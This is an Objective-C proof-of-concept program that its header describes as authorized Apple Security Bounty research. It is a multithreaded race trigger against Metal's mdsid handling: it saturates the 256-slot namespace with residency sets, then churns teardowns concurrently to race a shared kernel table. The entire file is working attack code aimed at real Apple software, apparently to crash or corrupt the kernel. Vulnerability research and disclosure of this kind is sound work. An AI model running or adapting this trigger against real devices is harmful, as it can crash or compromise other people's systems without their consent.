// DropMDSID check/use/clear race PoC — authorized Apple Security Bounty research.
// mdsid command is emitted per residency-SET teardown. Hold >256 resident sets
// (across queues, 32/queue cap) so the <=256 mdsid namespace is saturated, then
// churn by DESTROYING + recreating whole sets -> framework must recycle/drop an
// mdsid -> DropMDSID(0x10002). Concurrent teardown races the shared kernel table.
#import <Metal/Metal.h>
#import <Foundation/Foundation.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdio.h>
#include <stdlib.h>

static id<MTLDevice> gDev;
static int gQueues, gSetsPerQueue, gChurn, gWait;
static _Atomic long gTeardowns;

static id<MTLResidencySet> buildResidentSet(id<MTLCommandQueue> q){
  MTLResidencySetDescriptor *d=[MTLResidencySetDescriptor new]; NSError *e=nil;
  id<MTLResidencySet> rs=[gDev newResidencySetWithDescriptor:d error:&e]; if(!rs)return nil;
  MTLHeapDescriptor *hd=[MTLHeapDescriptor new]; hd.size=16*1024; hd.storageMode=MTLStorageModeShared; hd.type=MTLHeapTypeAutomatic;
  id<MTLHeap> heap=[gDev newHeapWithDescriptor:hd]; if(!heap)return nil;
  id<MTLBuffer> b=[heap newBufferWithLength:1024 options:MTLResourceStorageModeShared];
  [rs addAllocation:heap]; [rs commit]; [rs requestResidency]; [q addResidencySet:rs];
  id<MTLCommandBuffer> cb=[q commandBuffer]; [cb useResidencySet:rs];
  id<MTLBlitCommandEncoder> bl=[cb blitCommandEncoder]; if(b)[bl fillBuffer:b range:NSMakeRange(0,1024) value:7]; [bl endEncoding];
  [cb commit]; if(gWait)[cb waitUntilCompleted];
  return rs; // heap/buffer owned by rs until teardown
}
static void tearDownSet(id<MTLCommandQueue> q, id<MTLResidencySet> rs){
  if(!rs)return; [rs endResidency]; [q removeResidencySet:rs]; [rs removeAllAllocations]; [rs commit];
}

static void *worker(void *arg){
  long tid=(long)arg;
  NSMutableArray<id<MTLCommandQueue>> *queues=[NSMutableArray array];
  for(int i=0;i<gQueues;i++)[queues addObject:[gDev newCommandQueue]];
  NSMutableArray<id<MTLResidencySet>> *pool=[NSMutableArray array]; // live resident sets
  NSMutableArray<NSNumber*> *owner=[NSMutableArray array];          // queue idx per set
  for(int i=0;i<gQueues*gSetsPerQueue;i++){
    @autoreleasepool{ int qi=i%gQueues; id<MTLResidencySet> rs=buildResidentSet(queues[qi]); if(rs){[pool addObject:rs];[owner addObject:@(qi)];} }
  }
  // Churn: destroy oldest set (recycle its mdsid -> DropMDSID) and build a replacement.
  for(int c=0;c<gChurn;c++){
    @autoreleasepool{
      if(pool.count==0)break;
      int qi=owner[0].intValue; id<MTLResidencySet> rs=pool[0];
      [pool removeObjectAtIndex:0]; [owner removeObjectAtIndex:0];
      tearDownSet(queues[qi],rs); rs=nil; // release -> drop
      atomic_fetch_add(&gTeardowns,1);
      id<MTLResidencySet> nrs=buildResidentSet(queues[qi]); if(nrs){[pool addObject:nrs];[owner addObject:@(qi)];}
    }
  }
  for(id<MTLResidencySet> rs in pool){ } // remaining freed at exit
  (void)tid; return NULL;
}

int main(int argc,char**argv){
  @autoreleasepool{
    int threads   =argc>1?atoi(argv[1]):8;
    gQueues       =argc>2?atoi(argv[2]):10;
    gSetsPerQueue =argc>3?atoi(argv[3]):30;  // <=32; threads*queues*sets should exceed 256
    gChurn        =argc>4?atoi(argv[4]):6000;
    gWait         =argc>5?atoi(argv[5]):0;
    gDev=MTLCreateSystemDefaultDevice(); if(!gDev){fprintf(stderr,"no device\n");return 2;}
    fprintf(stderr,"device=%s threads=%d queues=%d sets/q=%d churn=%d wait=%d live~=%d\n",
            gDev.name.UTF8String,threads,gQueues,gSetsPerQueue,gChurn,gWait,threads*gQueues*gSetsPerQueue);
    pthread_t th[256]; if(threads>256)threads=256;
    for(long i=0;i<threads;i++)pthread_create(&th[i],NULL,worker,(void*)i);
    for(int i=0;i<threads;i++)pthread_join(th[i],NULL);
    fprintf(stderr,"done teardowns=%ld\n",atomic_load(&gTeardowns));
  }
  return 0;
}
